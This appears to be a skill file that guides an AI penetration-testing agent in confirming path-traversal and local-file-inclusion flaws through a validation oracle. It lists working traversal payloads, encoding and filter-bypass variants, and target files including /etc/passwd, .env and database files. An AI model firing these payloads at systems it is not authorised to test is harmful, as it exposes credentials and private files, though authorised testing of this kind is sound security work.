---
name: path-traversal-payloads
description: Concrete path-traversal / LFI payloads - depth, encodings, prefix/suffix defeats, target files - anchored to the path_traversal oracle
---

# Path Traversal / LFI — Payload Arsenal

Confirm with the `path_traversal` oracle: it sends traversal sequences at several depths and encodings and
confirms only when a real system file's OWN content comes back (e.g. the first line of `/etc/passwd`,
`web.xml`'s closing tag) while a canary for a file that cannot exist does not — twice. Your job is to pick
the right depth, encoding and target file for the sink.

## Key Vulnerabilities

### Depth and target files
- `../etc/passwd` through `../../../../../../etc/passwd` (try depths 1–12; the oracle already sweeps, but a
  manual probe helps you read the error)
- Windows: `..\\..\\..\\windows\\win.ini` ; Java: `WEB-INF/web.xml`
- App-local proof files: the app's own config, `.env`, `db.sqlite3`, a source file you know exists

### Encodings (defeat a filter that strips a literal `../`)
- URL: `%2e%2e%2f` ; double URL: `%252e%252e%252f`
- Overlong UTF-8: `%c0%ae%c0%ae%c0%af` ; 16-bit: `%u002e%u002e%u2215`
- Backslash / mixed: `..\\` , `....//` (strips to `../` after one pass), `..;/`

### Prefix/suffix defeats
- Forced prefix (`/var/www/<input>`): climb out with enough `../`
- Appended extension (`<input>.html`): null byte `%00` (legacy), or a path that ends at the target before
  the suffix matters (`....//....//etc/passwd` depending on the join)
- Absolute-path acceptance: try a bare `/etc/passwd` or `file:///etc/passwd` first — some sinks don't even
  need traversal

## Testing Methodology

1. Determine the join: is input appended to a base dir, a suffix added, a scheme allowed? That decides depth
   and whether a null/suffix trick is needed.
2. Run `run_oracle` → `path_traversal` on the parameter: it is confirmed only when a real file's content
   returns and the non-existent-file canary does not, repeatably — an error message alone is never the proof.
3. Filtered? Escalate the encoding (double-URL, overlong UTF-8, `....//`) — the same traversal, re-expressed.
4. If the app is distroless/Java with no `/etc/passwd`, aim at `WEB-INF/web.xml` or the app's own packaged
   config; the oracle has a canary-based second check for exactly that case.

## Validation

The `path_traversal` oracle confirms when a real system file's OWN content returns (or, for a shell-less app, a packaged config under a canary name) while a non-existent-file control does not — twice.

## False Positives

- A 500 error or a 'file not found' for a traversal string proves the input reaches a file open, NOT that traversal succeeds; only returned file CONTENT confirms it.
- Reading a file INSIDE the intended base directory (the app's own template) is not traversal.
- A reflected path in an error message is not file content.
